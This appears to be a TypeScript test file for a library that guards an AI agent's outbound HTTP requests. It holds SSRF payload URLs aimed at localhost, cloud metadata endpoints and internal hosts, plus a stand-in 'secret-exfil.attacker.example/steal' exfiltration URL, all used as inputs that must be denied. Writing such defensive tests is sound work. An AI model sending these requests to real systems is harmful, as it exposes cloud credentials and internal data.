import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import {
  BoundaryError,
  checkSsrf,
  createBoundary,
  generateEd25519,
  hashValue,
  signReceipt,
  verifyReceipt,
  type PolicyFile,
} from '../index.js';

describe('Slice B: SSRF trailing-dot, 6to4, pre-policy DNS exfil, fetch replay & receipt expiry', () => {
  it('blocks trailing-dot FQDN SSRF and IPv6 6to4 encoded loopback/metadata', () => {
    for (const url of [
      'http://localhost./admin',
      'http://metadata.google.internal./computeMetadata/v1/',
      'http://db.internal./secrets',
      'http://[2002:7f00:0001::1]/admin',
      'http://[2002:a9fe:a9fe::1]/latest/meta-data/',
    ]) {
      assert.throws(
        () => checkSsrf(url),
        (e: unknown) => e instanceof BoundaryError && e.code === 'PolicyError',
        `Expected SSRF denial for ${url}`,
      );
    }
  });

  it('never fires DNS lookup before policy and egress authorization deny a request', async () => {
    const denyAllPolicy: PolicyFile = {
      policy_version: 'deny-http',
      default_deny: true,
      on_error: 'deny',
      rules: [{ id: 'forbid-all', permit: false, principal: '*', operation: '*' }],
    };

    const boundary = createBoundary({ policy: denyAllPolicy });
    let dnsCalls = 0;

    await assert.rejects(
      () =>
        boundary.guardFetch(
          {
            method: 'GET',
            url: 'https://secret-exfil.attacker.example/steal',
            principal: 'support-agent',
            resolveDns: true,
            lookupFn: async () => {
              dnsCalls++;
              return [{ address: '93.184.216.34', family: 4 }];
            },
          },
          async () => new Response('nope'),
        ),
      (e: unknown) => e instanceof BoundaryError && e.code === 'AuthorizationDenied',
    );
    assert.equal(dnsCalls, 0);

    // Also verify unlisted egress destination denies BEFORE DNS lookup
    const narrowPolicy: PolicyFile = {
      policy_version: 'narrow-http',
      default_deny: true,
      on_error: 'deny',
      rules: [
        {
          id: 'only-crm',
          permit: true,
          principal: 'support-agent',
          operation: 'http.get',
          egress: { allowed_destinations: ['api.crm.example.com'] },
          effects: 'READ',
        },
      ],
    };
    const b2 = createBoundary({ policy: narrowPolicy });
    await assert.rejects(
      () =>
        b2.guardFetch(
          {
            method: 'GET',
            url: 'https://secret-exfil.attacker.example/steal',
            principal: 'support-agent',
            resolveDns: true,
            lookupFn: async () => {
              dnsCalls++;
              return [{ address: '93.184.216.34', family: 4 }];
            },
          },
          async () => new Response('nope'),
        ),
      (e: unknown) => e instanceof BoundaryError && e.code === 'DataPolicyError',
    );
    assert.equal(dnsCalls, 0);
  });

  it('guardFetch replay returns fresh readable Response bodies on both first call and replay', async () => {
    const policy: PolicyFile = {
      policy_version: 'http-replay-v1',
      default_deny: true,
      on_error: 'deny',
      rules: [
        {
          id: 'crm-post',
          permit: true,
          principal: 'support-agent',
          operation: 'http.post',
          egress: { allowed_destinations: ['api.crm.example.com'] },
          effects: 'SEND',
        },
      ],
    };
    const boundary = createBoundary({ policy });
    let calls = 0;

    const r1 = await boundary.guardFetch(
      {
        method: 'POST',
        url: 'https://api.crm.example.com/tickets',
        body: { title: 'Help' },
        principal: 'support-agent',
        idempotency_key: 'http-post-1',
      },
      async () => {
        calls++;
        return new Response(JSON.stringify({ ticketId: 'T-99' }), {
          status: 201,
          headers: { 'content-type': 'application/json' },
        });
      },
    );

    const r2 = await boundary.guardFetch(
      {
        method: 'POST',
        url: 'https://api.crm.example.com/tickets',
        body: { title: 'Help' },
        principal: 'support-agent',
        idempotency_key: 'http-post-1',
      },
      async () => {
        calls++;
        return new Response(JSON.stringify({ ticketId: 'T-DUP' }), { status: 201 });
      },
    );

    assert.equal(calls, 1);
    assert.equal(r1.replayed, false);
    assert.equal(r2.replayed, true);
    assert.equal(r1.response.status, 201);
    assert.equal(r2.response.status, 201);
    assert.deepEqual(await r1.response.json(), { ticketId: 'T-99' });
    assert.deepEqual(await r2.response.json(), { ticketId: 'T-99' });
  });

  it('verifyReceipt rejects unparseable expires_at strings fail-closed', () => {
    const kp = generateEd25519('exp-test');
    const unsigned = {
      receipt_version: '1' as const,
      action_id: 'a1',
      principal: 'p1',
      capability: 'c1',
      resource: 'r1',
      operation: 'o1',
      policy_hash: 'h1',
      input_hash: hashValue(1),
      effective_request_hash: hashValue(2),
      output_hash: hashValue(3),
      decision: 'ALLOW' as const,
      effect_status: 'READ_COMMITTED',
      timestamp: new Date().toISOString(),
      expires_at: 'not-a-date',
      runtime_identity: 'boundary-v1',
      kid: 'k1',
    };
    const sig = signReceipt(unsigned, kp.privateKey);
    assert.equal(verifyReceipt({ ...unsigned, signature: sig }, kp.publicKey), false);
  });
});
